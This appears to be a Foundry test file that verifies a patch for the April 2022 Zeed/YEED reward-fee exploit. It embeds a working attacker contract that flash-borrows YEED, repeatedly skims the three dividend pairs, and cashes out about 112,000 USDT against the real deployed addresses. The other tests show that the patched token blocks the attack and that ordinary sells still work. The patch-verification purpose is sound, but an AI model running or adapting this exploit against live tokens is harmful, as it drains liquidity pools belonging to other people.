// SPDX-License-Identifier: UNLICENSED
pragma solidity 0.8.10;

import "forge-std/Test.sol";
import "./../interface.sol";

// Patch verification for the Zeed / YEED (Apr 2022) reward-fee tri-crediting exploit.
//
// The fix (patch/fix.diff): YEED._takeReward credits swapPair / swapPairZeed / swapPairHo
// with usdtReward / zeedReward / hoReward (the slices it already computes and emits)
// instead of the full rewardFee to each. The patched runtime in
// patch/runtime/<address>.hex is the patched source (patch/src/YEED.sol) compiled with the
// on-chain contract's exact compiler settings; it is built by crypto-training's
// scripts/build-poc-patch.mjs and is the same code the EVM Playground runs in "Patched" mode.
//
// Run offline: _shared/run_poc.sh 2022-04-Zeed_exp --match-path test/Zeed_patch.sol -vv

IPancakeRouter constant Z_ROUTER = IPancakeRouter(payable(0x6CD71A07E72C514f5d511651F6808c6395353968));
IPancakePair constant Z_FLASH_PAIR = IPancakePair(0x33d5e574Bd1EBf3Ceb693319C2e276DaBE388399);
IPancakePair constant Z_USDT_YEED = IPancakePair(0xA7741d6b60A64b2AaE8b52186adeA77b1ca05054);
IPancakePair constant Z_HO_YEED = IPancakePair(0xbC70FA7aea50B5AD54Df1edD7Ed31601C350A91a);
IPancakePair constant Z_ZEED_YEED = IPancakePair(0x8893610232C87f4a38DC9B5Ab67cbc331dC615d6);
IERC20 constant Z_YEED = IERC20(0xe7748FCe1D1e2f2Fd2dDdB5074bD074745dDa8Ea);
IERC20 constant Z_USDT = IERC20(0x55d398326f99059fF775485246999027B3197955);
// The router cash-out (YEED -> HO -> USDT) goes through these two pairs of the router's factory.
address constant CASHOUT_YEED_HO = 0x6A15B419e03d9546b67715cD28c972B0219A6Fd8;
address constant CASHOUT_HO_USDT = 0x4374f82D2D6F65815C0783850fC36817Db16Bbfb;

/// The attack from test/Zeed_exp.sol (testExploit + pancakeCall), moved into its own
/// contract so it can run against both versions. As in the Playground's exploit, the
/// router cash-out runs inside the callback and the USDT stays in this contract.
/// `measureOnly` stops right after the harvest and reports the numbers in a revert.
contract ZeedAttacker {
    error Measured(uint256 borrowed, uint256 harvested, uint256 repayment);

    bool public measureOnly;

    constructor(bool _measureOnly) {
        measureOnly = _measureOnly;
    }

    function run() external {
        Z_YEED.approve(address(Z_ROUTER), type(uint256).max);
        (, uint112 reserve1,) = Z_FLASH_PAIR.getReserves();
        Z_FLASH_PAIR.swap(0, reserve1 - 1, address(this), new bytes(1));
    }

    function pancakeCall(address, uint256, uint256 amount1, bytes calldata) external {
        Z_YEED.transfer(address(Z_USDT_YEED), amount1);
        for (uint256 i = 0; i < 10; i++) {
            Z_USDT_YEED.skim(address(Z_HO_YEED));
            Z_HO_YEED.skim(address(Z_ZEED_YEED));
            Z_ZEED_YEED.skim(address(Z_USDT_YEED));
        }

        Z_USDT_YEED.skim(address(this));
        Z_HO_YEED.skim(address(this));
        Z_ZEED_YEED.skim(address(this));

        uint256 repayment = (amount1 * 1000) / 997;
        if (measureOnly) revert Measured(amount1, Z_YEED.balanceOf(address(this)), repayment);

        Z_YEED.transfer(msg.sender, repayment);

        address[] memory path = new address[](3);
        path[0] = address(Z_YEED);
        path[1] = Z_HO_YEED.token0();
        path[2] = Z_USDT_YEED.token0();
        Z_ROUTER.swapExactTokensForTokens(Z_YEED.balanceOf(address(this)), 0, path, address(this), block.timestamp + 120);
    }
}

contract ZeedPatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0xe7748fce1d1e2f2fd2dddb5074bd074745dda8ea.hex";

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8546", 17_132_514);
        vm.label(address(Z_YEED), "YEED");
        vm.label(address(Z_USDT_YEED), "YEED/USDT pair");
        vm.label(address(Z_HO_YEED), "YEED/HO pair");
        vm.label(address(Z_ZEED_YEED), "YEED/ZEED pair");
        vm.label(address(Z_FLASH_PAIR), "USDT/YEED flash pair");
    }

    function _applyPatch() internal {
        vm.etch(address(Z_YEED), vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    function _pairYeed() internal view returns (uint256 usdtPair, uint256 hoPair, uint256 zeedPair) {
        usdtPair = Z_YEED.balanceOf(address(Z_USDT_YEED));
        hoPair = Z_YEED.balanceOf(address(Z_HO_YEED));
        zeedPair = Z_YEED.balanceOf(address(Z_ZEED_YEED));
    }

    /// Control: on the original YEED the attack walks away with ~112,447 USDT.
    function test_vulnerable_exploitDrainsPairs() public {
        uint256 usdtInPairBefore = Z_USDT.balanceOf(CASHOUT_HO_USDT);
        ZeedAttacker attacker = new ZeedAttacker(false);
        attacker.run();
        uint256 profit = Z_USDT.balanceOf(address(attacker));
        emit log_named_decimal_uint("vulnerable: attacker USDT profit", profit, 18);
        emit log_named_decimal_uint(
            "vulnerable: HO/USDT pair USDT lost", usdtInPairBefore - Z_USDT.balanceOf(CASHOUT_HO_USDT), 18
        );
        assertGt(profit, 100_000 ether, "vulnerable YEED should be drained");
    }

    /// Control, measured: the skims return far more YEED than was borrowed.
    function test_vulnerable_skimsPrintYeed() public {
        ZeedAttacker attacker = new ZeedAttacker(true);
        (uint256 borrowed, uint256 harvested, uint256 repayment) = _measure(attacker);
        emit log_named_decimal_uint("vulnerable: YEED borrowed", borrowed, 18);
        emit log_named_decimal_uint("vulnerable: YEED harvested by skims", harvested, 18);
        assertGt(harvested, repayment, "skims return more than the flash repayment");
    }

    /// The patched YEED: the same attack cannot repay its flash loan and reverts; the
    /// pairs keep their YEED and USDT and the attacker gets nothing.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        (uint256 usdtPairBefore, uint256 hoPairBefore, uint256 zeedPairBefore) = _pairYeed();
        uint256 usdtInPairBefore = Z_USDT.balanceOf(CASHOUT_HO_USDT);
        uint256 yeedInCashoutBefore = Z_YEED.balanceOf(CASHOUT_YEED_HO);

        ZeedAttacker attacker = new ZeedAttacker(false);
        vm.expectRevert(bytes("ERC20: _transferStandard amount exceeds balance"));
        attacker.run();

        (uint256 usdtPairAfter, uint256 hoPairAfter, uint256 zeedPairAfter) = _pairYeed();
        assertEq(Z_USDT.balanceOf(address(attacker)), 0, "attacker gets no USDT");
        assertEq(Z_USDT.balanceOf(CASHOUT_HO_USDT), usdtInPairBefore, "HO/USDT pair keeps its USDT");
        assertEq(Z_YEED.balanceOf(CASHOUT_YEED_HO), yeedInCashoutBefore, "no YEED dumped into the YEED/HO cash-out pair");
        assertEq(usdtPairAfter, usdtPairBefore, "YEED/USDT pair keeps its YEED");
        assertEq(hoPairAfter, hoPairBefore, "YEED/HO pair keeps its YEED");
        assertEq(zeedPairAfter, zeedPairBefore, "YEED/ZEED pair keeps its YEED");
    }

    /// Why it reverts: on the patched code the skims hand back less YEED than was borrowed.
    function test_patched_skimsReturnLessThanBorrowed() public {
        _applyPatch();
        ZeedAttacker attacker = new ZeedAttacker(true);
        (uint256 borrowed, uint256 harvested, uint256 repayment) = _measure(attacker);
        emit log_named_decimal_uint("patched: YEED borrowed", borrowed, 18);
        emit log_named_decimal_uint("patched: YEED harvested by skims", harvested, 18);
        emit log_named_decimal_uint("patched: YEED repayment owed", repayment, 18);
        assertLt(harvested, borrowed, "skims no longer print YEED");
    }

    /// The fee still works: a sell into a pair pays 5% reward + 5% burn, and the reward is
    /// split 1/4 : 1/2 : 1/4 across the three dividend pairs, matching the emitted events.
    function test_patched_sellSplitsRewardFee() public {
        _applyPatch();
        address alice = makeAddr("alice");
        uint256 amount = 100 ether;
        deal(address(Z_YEED), alice, amount);

        (uint256 usdtPairBefore, uint256 hoPairBefore, uint256 zeedPairBefore) = _pairYeed();
        uint256 supplyBefore = Z_YEED.totalSupply();

        vm.prank(alice);
        Z_YEED.transfer(address(Z_USDT_YEED), amount);

        (uint256 usdtPairAfter, uint256 hoPairAfter, uint256 zeedPairAfter) = _pairYeed();
        uint256 fee = amount * 50 / 1000; // 5 YEED reward fee, 5 YEED burn fee
        assertEq(Z_YEED.balanceOf(alice), 0, "seller debited");
        assertEq(usdtPairAfter - usdtPairBefore, amount - 2 * fee + fee / 4, "YEED/USDT: net amount + usdtReward");
        assertEq(zeedPairAfter - zeedPairBefore, fee / 2, "YEED/ZEED: zeedReward");
        assertEq(hoPairAfter - hoPairBefore, fee / 4, "YEED/HO: hoReward");
        assertEq(supplyBefore - Z_YEED.totalSupply(), fee, "burn fee burned");
        // Balances moved by exactly what was debited minus the burn: no YEED created.
        assertEq(
            (usdtPairAfter + hoPairAfter + zeedPairAfter) - (usdtPairBefore + hoPairBefore + zeedPairBefore),
            amount - fee
        );
    }

    /// An honest holder can still sell YEED for USDT through the router on the patched token.
    function test_patched_routerSellStillWorks() public {
        _applyPatch();
        address alice = makeAddr("alice");
        deal(address(Z_YEED), alice, 10 ether);

        address[] memory path = new address[](2);
        path[0] = address(Z_YEED);
        path[1] = address(Z_USDT);
        vm.startPrank(alice);
        Z_YEED.approve(address(Z_ROUTER), type(uint256).max);
        Z_ROUTER.swapExactTokensForTokensSupportingFeeOnTransferTokens(10 ether, 0, path, alice, block.timestamp);
        vm.stopPrank();

        emit log_named_decimal_uint("patched: alice USDT for 10 YEED", Z_USDT.balanceOf(alice), 18);
        assertGt(Z_USDT.balanceOf(alice), 0, "alice received USDT");
        assertEq(Z_YEED.balanceOf(alice), 0, "alice sold all her YEED");
    }

    function _measure(ZeedAttacker attacker) internal returns (uint256, uint256, uint256) {
        try attacker.run() {
            revert("measureOnly run must revert with Measured");
        } catch (bytes memory err) {
            require(bytes4(err) == ZeedAttacker.Measured.selector, "unexpected revert");
            bytes memory args = new bytes(err.length - 4);
            for (uint256 i = 0; i < args.length; i++) args[i] = err[i + 4];
            return abi.decode(args, (uint256, uint256, uint256));
        }
    }
}
